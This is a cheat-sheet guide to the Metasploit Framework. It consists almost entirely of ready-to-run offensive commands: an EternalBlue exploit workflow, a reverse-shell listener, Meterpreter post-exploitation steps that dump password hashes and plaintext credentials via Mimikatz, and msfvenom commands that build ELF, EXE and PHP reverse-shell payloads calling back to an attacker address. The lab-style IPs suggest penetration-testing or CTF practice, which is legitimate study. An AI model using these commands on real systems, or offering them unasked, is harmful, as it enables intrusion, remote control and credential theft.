# Metasploit Framework — Complete Guide

- **Official Link**: https://www.metasploit.com/ | https://github.com/rapid7/metasploit-framework
- **Category**: Exploitation, Payload Generation & Post-Exploitation Framework
- **Install**: Pre-installed on Kali Linux (`msfconsole`)

---

## 1. Core `msfconsole` Workflow
```text
msfconsole -q                              # Start without banner
search type:exploit name:eternalblue       # Search modules
use exploit/windows/smb/ms17_010_eternalblue
info                                       # Read description, targets & references
show options                               # View required parameters
set RHOSTS 10.10.10.10                     # Target IP
set LHOST tun0                             # Attacker IP (supports interface name!)
set LPORT 4444
check                                      # Safe vulnerability check (when supported)
exploit -j                                 # Run exploit as a background job
sessions -l                                # List active sessions
sessions -i 1                              # Interact with session 1
```

---

## 2. Catching Any Reverse Shell (`multi/handler`)
```text
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST tun0
set LPORT 4444
run -j
```

---

## 3. Meterpreter Post-Exploitation Essentials
```text
sysinfo                                    # OS, hostname, architecture
getuid                                     # Current privilege context
ps                                         # List running processes
migrate <PID>                              # Migrate into a stable process (e.g. explorer.exe)
upload local.exe C:\\Windows\\Temp\\       # Upload file
download C:\\Users\\Admin\\secret.txt      # Download file
hashdump                                   # Dump local SAM password hashes (requires SYSTEM)
load kiwi                                  # Load Mimikatz extension
creds_all                                  # Dump plaintext/NTLM creds from memory
run post/multi/recon/local_exploit_suggester  # Suggest privilege escalation exploits
```

---

## 4. `msfvenom` Payload Generator
```bash
# Linux ELF reverse shell (stageless)
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f elf -o shell.elf

# Windows EXE Meterpreter (staged)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f exe -o shell.exe

# PHP web reverse shell
msfvenom -p php/reverse_php LHOST=10.10.14.5 LPORT=4444 -o shell.php
```
